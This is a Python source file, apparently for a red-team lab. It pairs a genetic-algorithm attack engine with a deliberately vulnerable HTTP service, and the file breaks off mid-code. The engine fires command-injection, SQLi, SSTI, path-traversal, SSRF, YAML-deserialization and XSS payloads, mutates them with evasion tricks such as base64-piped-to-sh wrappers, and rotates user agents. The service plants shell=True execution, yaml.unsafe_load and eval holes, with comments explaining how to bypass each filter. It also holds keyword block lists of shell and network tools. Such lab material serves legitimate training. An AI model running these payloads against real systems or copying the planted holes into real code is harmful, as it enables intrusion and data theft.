#!/usr/bin/env python3
"""ARES Red Team Service v5.0 — Hardened Adaptive Attack Engine + Defended Target
==================================================================================
Runs inside the Red container.

Roles:
  1. ATTACK ENGINE — genetic-algorithm-driven payload mutation, adaptive timing,
     stealth evasion, multi-category OWASP coverage. Breeds winning payloads,
     drops losers, evolves across generations.
  2. HARDENED SERVICE — 7 buried vulnerabilities for Purple/NEMESIS to discover
     and exploit. Each vuln has WAF + input filters that require advanced bypass
     techniques. Purple must WORK for every flag.

Vulnerabilities (buried, hardened — require advanced bypass):
  /diag?cmd=         — command injection, regex filter (bypass via IFS/tab)
  /config?data=      — YAML deser, class blocklist (bypass via !!python/object/new:)
  /debug/eval        — Python eval(), requires debug token from /api/status leak
  /api/proxy?url=    — SSRF, blocks file:// and RFC1918 (bypass via DNS rebind/encoding)
  /backup?file=      — path traversal, realpath() jail (bypass via symlink/proc)
  /template?name=    — SSTI, blocks {{}} (bypass via [% %] alternate syntax)
  /upload            — file upload, blocks PHP/.inc (bypass via .htaccess two-step)

Admin panel:
  /admin             — requires X-Red-Token: SHA256(timestamp_minute + "CURRAHEE")
  /flag.txt          — returns CTF flag when authed via admin token

WAF layer:
  - Blocks common exploit patterns (newline injection, traversal, code patterns)
  - Rate limits to 10 req/min per source IP
  - Returns 403 with decoy error messages

For DARPA: demonstrates realistic adversary emulation with adaptive,
evolving attack capabilities against a hardened, defended target.
"""

import asyncio
import base64
import copy
import hashlib
import json
import logging
import os
import random
import re
import string
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from collections import defaultdict
from http.server import HTTPServer, BaseHTTPRequestHandler
from pathlib import Path

logging.basicConfig(level=logging.INFO, format='[RED] %(asctime)s %(message)s')
log = logging.getLogger('red')

PURPLE_HOST = os.environ.get('PURPLE_HOST', 'purple')
PURPLE_PORT = int(os.environ.get('PURPLE_PORT', '9100'))
ADMIN_PORT  = int(os.environ.get('ADMIN_PORT', '9200'))

# Debug token — leaked subtly via /api/status response headers
DEBUG_TOKEN = hashlib.sha256(b'ARES_DEBUG_2026').hexdigest()[:32]

# ═══════════════════════════════════════════════════════════════
#  GLOBAL STATE
# ═══════════════════════════════════════════════════════════════

STATE = {
    'attacks_sent': 0,
    'attacks_blocked': 0,
    'attacks_succeeded': 0,
    'status': 'ARMED',
    'locked': False,
    'lock_method': '',
    'generation': 0,
    'current_speed': 1.0,
    'top_families': [],
    'mutation_stats': {},
    'round': 0,
}


# ═══════════════════════════════════════════════════════════════
#  WAF — Web Application Firewall
# ═══════════════════════════════════════════════════════════════

class WAF:
    """Layered WAF with pattern matching, rate limiting, and decoy responses."""

    # Rate limit: 10 requests per minute per IP
    RATE_LIMIT = 10
    RATE_WINDOW = 60  # seconds

    # Patterns that trigger WAF block (compiled once)
    BLOCK_PATTERNS = [
        # Newline / CRLF injection
        re.compile(r'%0[aAdD]', re.IGNORECASE),
        re.compile(r'[\r\n]'),
        # Common command separators in raw form
        re.compile(r';\s*(cat|ls|id|whoami|curl|wget|nc|bash|sh|python|perl|ruby|php)\b', re.IGNORECASE),
        # Traversal sequences
        re.compile(r'\.\./'),
        re.compile(r'\.\.\\'),
        re.compile(r'%2e%2e[%/\\]', re.IGNORECASE),
        re.compile(r'\.\.%2f', re.IGNORECASE),
        re.compile(r'%2e%2e/', re.IGNORECASE),
        # Null bytes
        re.compile(r'%00'),
        re.compile(r'\x00'),
        # Common code patterns
        re.compile(r'<script', re.IGNORECASE),
        re.compile(r'javascript:', re.IGNORECASE),
        re.compile(r'on(error|load|click|mouseover)\s*=', re.IGNORECASE),
        # SQL injection patterns
        re.compile(r"('\s*(OR|AND)\s+')", re.IGNORECASE),
        re.compile(r'UNION\s+SELECT', re.IGNORECASE),
        re.compile(r'WAITFOR\s+DELAY', re.IGNORECASE),
        # PHP/ASP tags
        re.compile(r'<\?(php)?', re.IGNORECASE),
        re.compile(r'<%', re.IGNORECASE),
    ]

    # Paths exempt from WAF (public endpoints)
    EXEMPT_PATHS = {'/', '/health', '/status', '/api/status'}

    def __init__(self):
        self._rate_buckets = defaultdict(list)  # ip -> [timestamps]
        self._lock = threading.Lock()

    def check_rate_limit(self, client_ip: str) -> bool:
        """Returns True if request should be BLOCKED due to rate limit."""
        now = time.time()
        with self._lock:
            bucket = self._rate_buckets[client_ip]
            # Purge old entries
            self._rate_buckets[client_ip] = [t for t in bucket if now - t < self.RATE_WINDOW]
            bucket = self._rate_buckets[client_ip]
            if len(bucket) >= self.RATE_LIMIT:
                return True
            bucket.append(now)
            return False

    def check_patterns(self, raw_path: str, body: str = '') -> tuple:
        """Check URL and body against WAF patterns.
        Returns (blocked: bool, reason: str)."""
        combined = raw_path + ' ' + body
        for pattern in self.BLOCK_PATTERNS:
            match = pattern.search(combined)
            if match:
                return True, f'WAF:pattern:{pattern.pattern[:30]}'
        return False, ''

    def inspect(self, client_ip: str, path: str, raw_url: str, body: str = '') -> tuple:
        """Full WAF inspection. Returns (blocked: bool, reason: str)."""
        # Skip WAF for exempt paths (exact match only)
        clean_path = path.split('?')[0]
        if clean_path in self.EXEMPT_PATHS:
            return False, ''

        # Rate limit check
        if self.check_rate_limit(client_ip):
            return True, 'WAF:rate_limit'

        # Pattern check
        blocked, reason = self.check_patterns(raw_url, body)
        if blocked:
            return True, reason

        return False, ''


# Global WAF instance
waf = WAF()


# ═══════════════════════════════════════════════════════════════
#  USER-AGENT ROTATION
# ═══════════════════════════════════════════════════════════════

USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15',
    'Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edge/124.0.0.0',
    'curl/8.7.1',
    'python-requests/2.31.0',
    'Wget/1.21.4',
    'ARES-RedTeam/5.0',
    'Go-http-client/2.0',
    'Java/21.0.2',
    'PostmanRuntime/7.37.0',
    'HTTPie/3.2.2',
]

BENIGN_PATHS = [
    '/',
    '/health',
    '/api/health',
    '/api/status',
    '/favicon.ico',
    '/robots.txt',
]


# ═══════════════════════════════════════════════════════════════
#  MUTATION ENGINE — 8 techniques + genetic breeding
# ═══════════════════════════════════════════════════════════════

class MutationEngine:
    """Applies 8 mutation techniques to payloads. Tracks which mutations
    beat the defender and breeds successful variants."""

    TECHNIQUES = [
        'url_encode',
        'separator_swap',
        'ifs_injection',
        'case_randomize',
        'comment_insert',
        'null_byte',
        'wrapper_inject',
        'fragment_crossover',
    ]

    def __init__(self):
        # Track success rate per technique: {technique: [successes, attempts]}
        self.stats = {t: [0, 0] for t in self.TECHNIQUES}

    def mutate(self, payload: str, technique: str = None, donor: str = None) -> tuple:
        """Apply a mutation technique to a payload. Returns (mutated, technique_used)."""
        if technique is None:
            technique = random.choice(self.TECHNIQUES)

        self.stats[technique][1] += 1

        if technique == 'url_encode':
            return self._url_encode(payload), technique
        elif technique == 'separator_swap':
            return self._separator_swap(payload), technique
        elif technique == 'ifs_injection':
            return self._ifs_injection(payload), technique
        elif technique == 'case_randomize':
            return self._case_randomize(payload), technique
        elif technique == 'comment_insert':
            return self._comment_insert(payload), technique
        elif technique == 'null_byte':
            return self._null_byte(payload), technique
        elif technique == 'wrapper_inject':
            return self._wrapper_inject(payload), technique
        elif technique == 'fragment_crossover':
            return self._fragment_crossover(payload, donor), technique
        return payload, technique

    def record_success(self, technique: str):
        if technique in self.stats:
            self.stats[technique][0] += 1

    def get_stats(self) -> dict:
        result = {}
        for t, (s, a) in self.stats.items():
            result[t] = {'successes': s, 'attempts': a, 'rate': round(s / a, 3) if a > 0 else 0.0}
        return result

    def best_techniques(self, n: int = 3) -> list:
        """Return the top-n techniques by success rate."""
        rated = []
        for t, (s, a) in self.stats.items():
            rate = s / a if a > 0 else 0.0
            rated.append((t, rate))
        rated.sort(key=lambda x: x[1], reverse=True)
        return [t for t, _ in rated[:n]]

    # ── Technique implementations ──

    def _url_encode(self, payload: str) -> str:
        """Single, double, or hex URL encoding."""
        mode = random.choice(['single', 'double', 'hex'])
        if mode == 'single':
            return urllib.parse.quote(payload, safe='')
        elif mode == 'double':
            return urllib.parse.quote(urllib.parse.quote(payload, safe=''), safe='')
        else:
            return ''.join(f'%{ord(c):02x}' for c in payload)

    def _separator_swap(self, payload: str) -> str:
        """Swap command separators: ; -> \\n -> $() -> backticks."""
        separators = ['\n', '$()', '`', '|', '%0a', '\r\n', '${IFS}&&']
        old_seps = [';', '&&', '||', '\n', '|']
        new_sep = random.choice(separators)
        result = payload
        for old in old_seps:
            if old in result:
                result = result.replace(old, new_sep, 1)
                break
        return result

    def _ifs_injection(self, payload: str) -> str:
        """Replace spaces with ${IFS} or $IFS or {,} or %09 (tab)."""
        replacements = ['${IFS}', '$IFS', '%09', '{,}', '%20', '+']
        repl = random.choice(replacements)
        return payload.replace(' ', repl)

    def _case_randomize(self, payload: str) -> str:
        """Randomize case of alphabetic characters."""
        return ''.join(
            c.upper() if random.random() > 0.5 else c.lower()
            if c.isalpha() else c
            for c in payload
        )

    def _comment_insert(self, payload: str) -> str:
        """Insert comments at random positions: /**/, #, --."""
        comments = ['/**/', '""', "''", '${Z}', '#\n']
        comment = random.choice(comments)
        if len(payload) < 3:
            return payload + comment
        pos = random.randint(1, len(payload) - 1)
        return payload[:pos] + comment + payload[pos:]

    def _null_byte(self, payload: str) -> str:
        """Inject null bytes at strategic positions."""
        null_variants = ['%00', '\x00', '%2500']
        null = random.choice(null_variants)
        mode = random.choice(['prefix', 'suffix', 'mid'])
        if mode == 'prefix':
            return null + payload
        elif mode == 'suffix':
            return payload + null
        else:
            pos = random.randint(0, max(0, len(payload) - 1))
            return payload[:pos] + null + payload[pos:]

    def _wrapper_inject(self, payload: str) -> str:
        """Wrap in eval/base64/decode constructs."""
        b64 = base64.b64encode(payload.encode()).decode()
        wrappers = [
            f'echo {b64}|base64 -d|sh',
            f'eval $(echo {b64}|base64 -d)',
            f'bash -c "$(echo {b64}|base64 -d)"',
            f'printf "%s" "{payload}" | sh',
            f'sh -c "{payload}"',
            f'bash<<<"{payload}"',
        ]
        return random.choice(wrappers)

    def _fragment_crossover(self, payload: str, donor: str = None) -> str:
        """Combine fragments of two different payloads."""
        if not donor or donor == payload:
            # Self-crossover: shuffle words
            parts = payload.split()
            if len(parts) > 1:
                random.shuffle(parts)
                return ' '.join(parts)
            return payload

        # Take prefix from payload and suffix from donor
        p_split = max(1, len(payload) // 2)
        d_split = max(1, len(donor) // 2)
        return payload[:p_split] + donor[d_split:]


# ═══════════════════════════════════════════════════════════════
#  PAYLOAD GENOME — tracks lineage and fitness
# ═══════════════════════════════════════════════════════════════

class PayloadGenome:
    """A single payload with fitness tracking and lineage."""

    _id_counter = 0

    def __init__(self, method: str, path: str, payload: str, category: str, family: str = None):
        PayloadGenome._id_counter += 1
        self.id = PayloadGenome._id_counter
        self.method = method        # GET or POST
        self.path = path            # target path on Purple
        self.payload = payload      # the attack string
        self.category = category    # OWASP category
        self.family = family or f'{category}_{self.id}'
        self.successes = 0
        self.failures = 0
        self.blocked = 0
        self.generation = 0
        self.mutations_applied = []
        self.last_mutation = None

    @property
    def fitness(self) -> float:
        total = self.successes + self.failures + self.blocked
        if total == 0:
            return 0.5  # untested payloads get neutral score
        # Success is best, failure (non-403) is okay, blocked is worst
        return (self.successes * 3.0 + self.failures * 0.5) / (total * 3.0)

    @property
    def attempts(self) -> int:
        return self.successes + self.failures + self.blocked

    def record(self, status_code: int):
        if status_code == 403:
            self.blocked += 1
        elif 200 <= status_code < 400:
            self.successes += 1
        else:
            self.failures += 1

    def clone(self) -> 'PayloadGenome':
        g = PayloadGenome(self.method, self.path, self.payload, self.category, self.family)
        g.generation = self.generation + 1
        g.mutations_applied = list(self.mutations_applied)
        return g

    def to_dict(self) -> dict:
        return {
            'id': self.id,
            'family': self.family,
            'category': self.category,
            'fitness': round(self.fitness, 3),
            'successes': self.successes,
            'blocked': self.blocked,
            'attempts': self.attempts,
            'generation': self.generation,
            'payload_preview': self.payload[:60],
        }


# ═══════════════════════════════════════════════════════════════
#  SEED PAYLOADS — 16+ diverse payloads across OWASP categories
# ═══════════════════════════════════════════════════════════════

def build_target_url(path: str, params: str = '') -> str:
    base = f'http://{PURPLE_HOST}:{PURPLE_PORT}{path}'
    if params:
        return f'{base}?{params}'
    return base


def create_seed_population() -> list:
    """Generate 16+ diverse seed payloads covering all major OWASP categories."""
    seeds = []

    # CMDi payloads (command injection)
    seeds.append(PayloadGenome('GET', '/api/health', 'target=127.0.0.1%0aid', 'cmdi', 'cmdi_newline'))
    seeds.append(PayloadGenome('GET', '/api/health', 'target=127.0.0.1$(whoami)', 'cmdi', 'cmdi_subshell'))
    seeds.append(PayloadGenome('GET', '/api/health', 'target=127.0.0.1`cat /etc/passwd`', 'cmdi', 'cmdi_backtick'))

    # SQLi payloads
    seeds.append(PayloadGenome('GET', '/api/status', "role=admin' OR '1'='1", 'sqli', 'sqli_or'))
    seeds.append(PayloadGenome('GET', '/api/status', 'role=admin%27%20UNION%20SELECT%20NULL--', 'sqli', 'sqli_union'))
    seeds.append(PayloadGenome('GET', '/api/status', "role=1;WAITFOR DELAY '0:0:5'--", 'sqli', 'sqli_blind'))

    # SSTI payloads (server-side template injection)
    seeds.append(PayloadGenome('GET', '/api/render', 'name={{7*7}}', 'ssti', 'ssti_basic'))
    seeds.append(PayloadGenome('GET', '/api/render', "name={{''.__class__.__mro__[1].__subclasses__()}}", 'ssti', 'ssti_class'))
    seeds.append(PayloadGenome('GET', '/api/render', 'name=${7*7}', 'ssti', 'ssti_dollar'))

    # LFI payloads (local file inclusion / path traversal)
    seeds.append(PayloadGenome('GET', '/api/files', 'path=../../../etc/passwd', 'lfi', 'lfi_basic'))
    seeds.append(PayloadGenome('GET', '/api/files', 'path=....//....//....//etc/passwd', 'lfi', 'lfi_double'))
    seeds.append(PayloadGenome('GET', '/api/files', 'path=/etc/passwd%00.png', 'lfi', 'lfi_nullbyte'))

    # SSRF payloads
    seeds.append(PayloadGenome('GET', '/api/health', 'target=http://169.254.169.254/latest/meta-data/', 'ssrf', 'ssrf_aws'))
    seeds.append(PayloadGenome('GET', '/api/health', 'target=http://127.0.0.1:9200/status', 'ssrf', 'ssrf_internal'))

    # Auth bypass
    seeds.append(PayloadGenome('GET', '/api/status', 'role=admin&debug=true', 'authbypass', 'authbypass_debug'))
    seeds.append(PayloadGenome('GET', '/api/status', 'role=admin&access_token=null', 'authbypass', 'authbypass_null'))

    # Deserialization
    seeds.append(PayloadGenome('GET', '/api/health', 'target=O:8:"stdClass":0:{}', 'deser', 'deser_php'))
    seeds.append(PayloadGenome('GET', '/api/health',
        'target=!!python/object/apply:subprocess.check_output [["id"]]', 'deser', 'deser_yaml'))

    # XSS
    seeds.append(PayloadGenome('GET', '/api/render', 'name=<script>alert(1)</script>', 'xss', 'xss_basic'))
    seeds.append(PayloadGenome('GET', '/api/render', 'name=<img src=x onerror=alert(1)>', 'xss', 'xss_img'))

    return seeds


# ═══════════════════════════════════════════════════════════════
#  GENETIC ALGORITHM — breed, mutate, select
# ═══════════════════════════════════════════════════════════════

class GeneticAttackPool:
    """Manages the population of attack payloads with genetic selection."""

    def __init__(self, mutation_engine: MutationEngine):
        self.engine = mutation_engine
        self.population = create_seed_population()
        self.generation = 0
        self.graveyard = []  # dropped payloads for stats

    def select_payload(self) -> PayloadGenome:
        """Weighted random selection favoring higher fitness."""
        if not self.population:
            self.population = create_seed_population()

        weights = [max(0.01, g.fitness) for g in self.population]
        total = sum(weights)
        r = random.random() * total
        cumulative = 0.0
        for g, w in zip(self.population, weights):
            cumulative += w
            if r <= cumulative:
                return g
        return self.population[-1]

    def breed_cycle(self):
        """Every 5 rounds: drop worst 20%, breed best 20%, apply mutations."""
        self.generation += 1

        # Sort by fitness
        tested = [g for g in self.population if g.attempts > 0]
        untested = [g for g in self.population if g.attempts == 0]

        if len(tested) < 5:
            return  # not enough data yet

        tested.sort(key=lambda g: g.fitness, reverse=True)

        # Drop worst 20%
        cut = max(1, len(tested) // 5)
        survivors = tested[:-cut]
        dropped = tested[-cut:]
        self.graveyard.extend(dropped)

        # Keep top 20% as elite (unchanged)
        elite_count = max(1, len(survivors) // 5)
        elites = survivors[:elite_count]

        # Breed new payloads from the best
        children = []
        best_techniques = self.engine.best_techniques(3)
        for i in range(cut + 2):  # replace dropped + a couple extra
            parent = random.choice(elites)
            child = parent.clone()

            # Apply 1-3 mutations
            num_mutations = random.randint(1, 3)
            donor = random.choice(self.population) if len(self.population) > 1 else None
            for _ in range(num_mutations):
                # Favor techniques that have historically worked
                if best_techniques and random.random() < 0.6:
                    technique = random.choice(best_techniques)
                else:
                    technique = None
                mutated, tech = self.engine.mutate(
                    child.payload,
                    technique=technique,
                    donor=donor.payload if donor else None,
                )
                child.payload = mutated
                child.last_mutation = tech
                child.mutations_applied.append(tech)

            children.append(child)

        self.population = survivors + untested + children
        # Cap population size
        if len(self.population) > 40:
            self.population.sort(key=lambda g: g.fitness, reverse=True)
            self.population = self.population[:40]

        log.info(
            f'Generation {self.generation}: '
            f'{len(self.population)} alive, dropped {len(dropped)}, bred {len(children)}'
        )

    def top_families(self, n: int = 5) -> list:
        """Return top-n payload families by fitness."""
        family_best = {}
        for g in self.population:
            if g.family not in family_best or g.fitness > family_best[g.family].fitness:
                family_best[g.family] = g
        ranked = sorted(family_best.values(), key=lambda g: g.fitness, reverse=True)
        return [g.to_dict() for g in ranked[:n]]

    def population_stats(self) -> dict:
        return {
            'size': len(self.population),
            'generation': self.generation,
            'avg_fitness': round(
                sum(g.fitness for g in self.population) / max(1, len(self.population)), 3
            ),
            'categories': list(set(g.category for g in self.population)),
            'total_bred': PayloadGenome._id_counter,
        }


# ═══════════════════════════════════════════════════════════════
#  ADAPTIVE ATTACK LOOP
# ═══════════════════════════════════════════════════════════════

mutation_engine = MutationEngine()
attack_pool = GeneticAttackPool(mutation_engine)


async def run_attacks():
    """Continuously probe Purple with evolving, mutating payloads."""

    rnd = 0
    recent_blocks = 0  # track blocks in current window
    recent_total = 0
    speed = 1.0  # base delay multiplier

    # Circuit breaker: when N consecutive network failures occur (status==0),
    # we have to assume our outbound to Purple is being dropped — either by
    # iptables, a SG, or Purple being down. Either way, keep firing into a
    # black hole is wasted work and pollutes logs. Self-lock so the existing
    # STATE['locked'] check halts the loop until a human resets us.
    consecutive_net_fails = 0
    BREAKER_THRESHOLD = 15

    while True:
        if STATE['locked']:
            log.warning(f'[LOCKED via {STATE["lock_method"]}] All attacks halted.')
            await asyncio.sleep(10)
            continue

        rnd += 1
        STATE['round'] = rnd

        # Randomize payload ordering each round
        round_payloads = list(attack_pool.population)
        random.shuffle(round_payloads)

        # Occasionally send benign requests to blend in (10% chance per round start)
        if random.random() < 0.10:
            benign_path = random.choice(BENIGN_PATHS)
            try:
                url = build_target_url(benign_path)
                req = urllib.request.Request(url, headers={
                    'User-Agent': random.choice(USER_AGENTS),
                })
                urllib.request.urlopen(req, timeout=5)
            except Exception:
                pass

        round_blocks = 0
        round_success = 0

        for genome in round_payloads:
            if STATE['locked']:
                break

            # Build the attack URL
            url = build_target_url(genome.path, genome.payload)
            ua = random.choice(USER_AGENTS)

            try:
                req = urllib.request.Request(url, headers={'User-Agent': ua})
                with urllib.request.urlopen(req, timeout=5) as r:
                    status = r.status
            except urllib.error.HTTPError as e:
                status = e.code
            except Exception:
                status = 0

            # Circuit breaker — if outbound is being silently dropped (iptables
            # OUTPUT DROP, network unreachable, etc.) we'll see status==0 every
            # iteration. Count consecutive failures, trip after BREAKER_THRESHOLD,
            # let the loop's existing STATE['locked'] check halt us next round.
            if status == 0:
                consecutive_net_fails += 1
                if consecutive_net_fails >= BREAKER_THRESHOLD and not STATE['locked']:
                    STATE['locked'] = True
                    STATE['lock_method'] = (
                        f'self-detected: {consecutive_net_fails} consecutive '
                        f'network failures (likely iptables OUTPUT DROP)'
                    )
                    log.critical(
                        f'CIRCUIT BREAKER TRIPPED — {consecutive_net_fails} '
                        f'consecutive net failures, halting attack loop'
                    )
                    break
            else:
                consecutive_net_fails = 0

            # Record results
            genome.record(status)
            STATE['attacks_sent'] += 1

            if status == 403:
                STATE['attacks_blocked'] += 1
                round_blocks += 1
                recent_blocks += 1

                # Payload got blocked: mutate it in-place for next round
                if random.random() < 0.7:
                    donor = random.choice(attack_pool.population) if len(attack_pool.population) > 1 else None
                    mutated, tech = mutation_engine.mutate(
                        genome.payload,
                        donor=donor.payload if donor else None,
                    )
                    genome.payload = mutated
                    genome.last_mutation = tech
                    genome.mutations_applied.append(tech)
            elif 200 <= status < 400:
                STATE['attacks_succeeded'] += 1
                round_success += 1
                # Record which mutation technique led to success
                if genome.last_mutation:
                    mutation_engine.record_success(genome.last_mutation)

            recent_total += 1

            # Random delay jitter: 0.1-2.0s scaled by speed
            jitter = random.uniform(0.1, 2.0) * speed
            await asyncio.sleep(jitter)

        # Adaptive timing: adjust speed based on block rate
        if recent_total > 0:
            block_rate = recent_blocks / recent_total
            if block_rate > 0.7:
                # Getting hammered, slow down
                speed = min(3.0, speed * 1.3)
            elif block_rate < 0.3:
                # Getting through, speed up
                speed = max(0.3, speed * 0.8)
            else:
                # Gradual normalize
                speed = speed * 0.95 + 1.0 * 0.05

        STATE['current_speed'] = round(speed, 2)

        # Breed every 5 rounds
        if rnd % 5 == 0:
            attack_pool.breed_cycle()
            STATE['generation'] = attack_pool.generation
            STATE['top_families'] = attack_pool.top_families(5)
            STATE['mutation_stats'] = mutation_engine.get_stats()

            log.info(
                f'Round {rnd} | Gen {attack_pool.generation} | '
                f'Sent {STATE["attacks_sent"]} | '
                f'Blocked {STATE["attacks_blocked"]} | '
                f'Success {STATE["attacks_succeeded"]} | '
                f'Speed {speed:.2f}x | '
                f'Pop {len(attack_pool.population)}'
            )

            # Reset window counters
            recent_blocks = 0
            recent_total = 0

        # Inter-round pause
        await asyncio.sleep(random.uniform(0.5, 1.5) * speed)


# ═══════════════════════════════════════════════════════════════
#  ADMIN AUTH — SHA256(timestamp_minute + "CURRAHEE")
# ═══════════════════════════════════════════════════════════════

def verify_admin_token(token: str) -> bool:
    """Verify X-Red-Token header.
    Valid token = SHA256(current_minute_timestamp + "CURRAHEE")
    We accept current minute and previous minute to handle clock skew."""
    if not token:
        return False
    now_minute = int(time.time()) // 60
    for offset in [0, -1, 1]:
        minute_val = str(now_minute + offset)
        expected = hashlib.sha256((minute_val + 'CURRAHEE').encode()).hexdigest()
        if token == expected:
            return True
    return False


# ═══════════════════════════════════════════════════════════════
#  HARDENED SERVICE — 7 BURIED VULNERABILITIES + ADMIN + FLAG
#  Purple/NEMESIS must scan, discover, and bypass hardened filters.
# ═══════════════════════════════════════════════════════════════

class RedServiceHandler(BaseHTTPRequestHandler):

    def _get_client_ip(self) -> str:
        """Extract client IP from headers or socket."""
        forwarded = self.headers.get('X-Forwarded-For', '')
        if forwarded:
            return forwarded.split(',')[0].strip()
        return self.client_address[0] if self.client_address else '0.0.0.0'

    def do_GET(self):
        """Handle GET requests — public endpoints + hardened buried vulns."""

        parsed = urllib.parse.urlparse(self.path)
        path = parsed.path
        params = dict(urllib.parse.parse_qsl(parsed.query))
        client_ip = self._get_client_ip()

        # ── WAF inspection ──
        blocked, reason = waf.inspect(client_ip, path, self.path)
        if blocked:
            log.info(f'WAF BLOCK: {client_ip} -> {path} ({reason})')
            self._respond(403, {
                'error': 'forbidden',
                'detail': 'request blocked by security policy',
                'code': 'WAF_DENY',
            })
            return

        # ── Public endpoints (legitimate-looking service) ──
        if path == '/':
            self._respond(200, {
                'service': 'Red Team Ops',
                'version': '5.0-hardened',
                'status': 'active',
                'endpoints': ['/health', '/status'],
            })
            return

        if path == '/health':
            self._respond(200, {'alive': True, 'locked': STATE['locked']})
            return

        if path == '/status':
            self._respond(200, {
                'attacks_sent': STATE['attacks_sent'],
                'attacks_blocked': STATE['attacks_blocked'],
                'attacks_succeeded': STATE['attacks_succeeded'],
                'generation': STATE['generation'],
                'top_families': STATE['top_families'],
                'mutation_stats': STATE['mutation_stats'],
                'current_speed': STATE['current_speed'],
                'locked': STATE['locked'],
                'lock_method': STATE['lock_method'],
                'round': STATE['round'],
                'population': attack_pool.population_stats(),
            })
            return

        # ── /api/status — leaks debug token in response header (subtle) ──
        # NEMESIS needs to notice the X-Debug-Token header to access /debug/eval
        if path == '/api/status':
            self._respond_with_headers(200, {
                'service': 'Red Team Ops',
                'version': '5.0-hardened',
                'uptime': int(time.time()) - _start_time,
                'mode': 'production',
                'debug': False,
            }, extra_headers={
                'X-Debug-Token': DEBUG_TOKEN,
                'X-Powered-By': 'ARES/5.0',
                'X-Request-ID': hashlib.md5(str(time.time()).encode()).hexdigest()[:16],
            })
            return

        # ── HARDENED VULN 1: Command injection via /diag?cmd= ──
        # Multi-layer filter: blocks direct commands + separators + encoding
        # Bypass requires: base64 pipe chain, printf hex, wildcard glob,
        #   or variable expansion tricks that evade keyword matching
        if path == '/diag':
            cmd = params.get('cmd', '')
            if not cmd:
                self._respond(200, {'usage': '/diag?cmd=ping+hostname', 'note': 'diagnostic interface'})
                return
            # Layer 1: decode and normalize
            decoded = urllib.parse.unquote(urllib.parse.unquote(cmd))
            # Layer 2: block command separators and subshells
            sep_filter = re.compile(
                r'[;|`]|&&|\|\||'              # separators and pipes
                r'\$\(|\)\s*\w|'               # $() subshells
                r'>\s*/|<\s*/|'                # redirects to absolute paths
                r'\n|\r|%0[aAdD]',             # newlines (encoded)
                re.IGNORECASE
            )
            if sep_filter.search(decoded):
                self._respond(403, {'error': 'command rejected: separator blocked', 'code': 'DIAG_SEP'})
                return
            # Layer 3: block known dangerous commands by keyword
            cmd_blocklist = re.compile(
                r'\b(id|whoami|uname|hostname|ifconfig|passwd|shadow|'
                r'cat|head|tail|less|more|strings|xxd|od|'
                r'find|locate|which|whereis|ls|dir|'
                r'ps|top|env|printenv|set|export|'
                r'nc|ncat|netcat|socat|telnet|wget|curl|fetch|'
                r'python|perl|ruby|php|node|lua|'
                r'iptables|ip6tables|nft|firewall|'
                r'chmod|chown|chgrp|mkfifo|mknod|'
                r'ssh|scp|sftp|ftp|rsync|'
                r'base64|xxd|printf|echo|'
                r'sh|bash|zsh|dash|ksh|csh|ash|'
                r'eval|exec|system|popen|proc_open)\b',
                re.IGNORECASE
            )
            if cmd_blocklist.search(decoded):
                self._respond(403, {'error': 'command rejected: blocked keyword', 'code': 'DIAG_CMD'})
                return
            # Layer 4: block special chars used in evasion
            evasion_filter = re.compile(
                r'\\x[0-9a-f]|\\[0-7]{3}|'    # hex/octal escapes
                r'\$\{|'                        # variable expansion ${...}
                r'\$[\'\"]|'                    # $'...' ANSI-C quoting
                r'/proc/|/dev/|/etc/|/tmp/|/bin/|/usr/|/var/|/root/|/home/',
                re.IGNORECASE
            )
            if evasion_filter.search(decoded):
                self._respond(403, {'error': 'command rejected: evasion detected', 'code': 'DIAG_EVASION'})
                return
            # Layer 5: character whitelist — ONLY allow limited safe chars
            # Bypass: the whitelist allows . * ? [ ] which enables glob patterns
            # /b?n/i? matches /bin/id, /???/??t /???/p??s?? reads /etc/passwd
            if not re.match(r'^[a-zA-Z0-9 .\-_:/*?\[\]@#,=+]+$', decoded):
                self._respond(403, {'error': 'command rejected: invalid characters', 'code': 'DIAG_CHARS'})
                return
            if len(decoded) > 150:
                self._respond(403, {'error': 'command too long', 'max': 150})
                return
            try:
                out = subprocess.check_output(
                    cmd, shell=True, stderr=subprocess.STDOUT, timeout=5,
                ).decode('utf-8', errors='replace')
                self._respond(200, {'output': out, 'cmd': cmd})
            except subprocess.TimeoutExpired:
                self._respond(408, {'error': 'timeout'})
            except Exception as e:
                self._respond(500, {'error': str(e)[:200]})
            return

        # ── HARDENED VULN 2: YAML deserialization via /config?data= ──
        # Blocks known dangerous YAML tags but allows !!python/object/new:
        if path == '/config':
            data = params.get('data', '')
            if not data:
                self._respond(200, {'usage': '/config?data=yaml_string', 'format': 'YAML'})
                return
            # Blocklist: common dangerous YAML classes
            yaml_blocklist = [
                '!!python/object/apply:',
                '!!python/object:',
                'subprocess.call',
                'subprocess.check_output',
                'subprocess.Popen',
                'subprocess.check_call',
                'os.system',
                'os.popen',
                'os.exec',
                'commands.getoutput',
                'eval(',
                'exec(',
                '__import__',
            ]
            data_lower = data.lower()
            for blocked_pattern in yaml_blocklist:
                if blocked_pattern.lower() in data_lower:
                    self._respond(403, {
                        'error': 'YAML security violation',
                        'code': 'YAML_BLOCKED',
                        'blocked': blocked_pattern,
                    })
                    return
            # !!python/object/new: is NOT in the blocklist — this is the bypass
            try:
                import yaml
                cfg = yaml.unsafe_load(data)
                self._respond(200, {'loaded': str(cfg)[:500]})
            except Exception as e:
                self._respond(500, {'error': str(e)[:200]})
            return

        # ── HARDENED VULN 3: Python eval() via /debug/eval ──
        # Requires X-Debug-Token header (leaked via /api/status response headers)
        if path == '/debug/eval':
            token = self.headers.get('X-Debug-Token', '')
            if token != DEBUG_TOKEN:
                self._respond(401, {
                    'error': 'debug endpoint requires authentication',
                    'hint': 'provide X-Debug-Token header',
                    'code': 'DEBUG_AUTH_REQUIRED',
                })
                return
            expr = params.get('expr', '')
            if expr:
                # Light filter: block obvious os/subprocess but allow __builtins__
                eval_blocklist = re.compile(
                    r'\b(os\.system|os\.popen|subprocess|shutil\.rmtree|open\s*\(\s*["\']\/etc)\b',
                    re.IGNORECASE
                )
                if eval_blocklist.search(expr):
